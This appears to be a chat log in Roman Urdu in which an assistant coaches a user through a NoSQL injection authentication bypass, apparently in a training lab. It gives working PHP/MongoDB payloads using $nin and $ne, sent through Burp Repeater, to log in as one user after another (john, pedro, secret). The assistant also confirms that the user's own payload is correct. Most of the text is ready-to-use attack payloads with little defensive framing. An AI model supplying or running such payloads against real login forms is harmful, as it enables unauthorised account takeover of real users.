# Loggin in as Other Users

### `$nin` Kaise Kaam Karta Hai?

`$nin` MongoDB ko kehta hai ke woh documents return karo jin ki field **di gayi list mein maujood na ho**.

* **Sirf `admin` ko skip karna:**
```php
['username' => ['$nin' => ['admin']], 'password' => ['$ne' => 'aweasdf']]

```


Matlab: aisa user do jo `admin` na ho aur password `aweasdf` na ho.
* **Mazeed users skip karna (jaise `jude`):**
```php
['username' => ['$nin' => ['admin', 'jude']], 'password' => ['$ne' => 'aweasdf']]

```


Is tarah list barha kar tum aik-aik account skip karte jaate ho aur baaki users ke accounts tak pohnch sakte ho (`jude` sirf example hai).

### Burp / HTTP Body Mein Array Syntax

PHP mein array bhejne ke liye indexed bracket notation kaam aati hai:

```text
user[$nin][0]=admin&pass[$ne]=aweasdf

```

Aur doosre user ke liye:

```text
user[$nin][0]=admin&user[$nin][1]=jude&pass[$ne]=aweasdf

```

### Practical Note

* Agar collection mein **sirf 1 ya 2 users** hon to `$nin` se zyada accounts nahi milenge.
* Real apps mein `$ne` ya `$nin` tab hi kaam karta hai jab input validation/type-checking na ho (aur aksar apps `findOne` ke saath first match hi uthati hain).

# Q 

ab 2 users john or pedro nikal aye hain ab 3 user ko nikalny ky liye kya payload hoa

# A 

Ab jab tumhe pehle do users (`john` aur `pedro`) mil gaye hain, to teesray user ko nikalne ke liye tumhein `$nin` (not in) ki list mein un dono ke usernames shamil kar ke unhein ignore karna hoga.

### HTTP POST Body Payload (Burp Repeater ke liye):

```text
user[$nin][0]=john&user[$nin][1]=pedro&pass[$ne]=aweasdf

```

*(Note: Agar pehle user ka naam `admin` bhi tha to usay bhi list mein shamil rakhna zaroori hai, warna `admin` dobara wapas aa jayega. Is surat mein payload yeh hoga:)*

```text
user[$nin][0]=admin&user[$nin][1]=john&user[$nin][2]=pedro&pass[$ne]=aweasdf

```

### Backend Query Structure:

Yeh payload database ko yeh filter bhejega:

```php
['username' => ['$nin' => ['john', 'pedro']], 'password' => ['$ne' => 'aweasdf']]

```

Is se database `john` aur `pedro` ko chhor kar collection mein maujood agla (teesra) user return kar dega.

# Q 

ab aik or user secret nikal aaya too mane khud sy payload bnaya hai dekho kya yeh bilkul sahi hai 

user[$nin][0]=admin&user[$nin][1]=john&user[$nin][2]=secret&user[$nin][3]=pedro&pass[$ne]=aweasdf

# A

**Haan, syntax aur logic bilkul sahi hai** — tumne `$nin` ki list mein `admin`, `john`, `secret`, aur `pedro` ko sequential indices (`0`, `1`, `2`, `3`) ke saath daala hai, aur `pass[$ne]=aweasdf` bhi theek laga hai.

### PHP Kaise Parse Karega?

Yeh payload backend mein is filter mein badal jayega:

```php
[
    'username' => ['$nin' => ['admin', 'john', 'secret', 'pedro']],
    'password' => ['$ne' => 'aweasdf']
]

```

### Do Chhote Check Points (Lab Accuracy Ke Liye)

* **Order zaroori nahi, par duplicates na hon:** `$nin` aik set/list hai, isliye order se farq nahi parta, bas koi naam repeat na ho.
* **Kya pehle `admin` aaya tha?** Pichli turn mein tumne `john` aur `pedro` ka zikar kiya tha; agar `admin` pehle skip ho chuka tha to usay rakhna sahi hai, lekin agar collection mein `admin` tha hi nahi to extra hone se koi nuqsan nahi—bas agla available user mil jayega (ya collection khatam hone par login fail ho jayega).
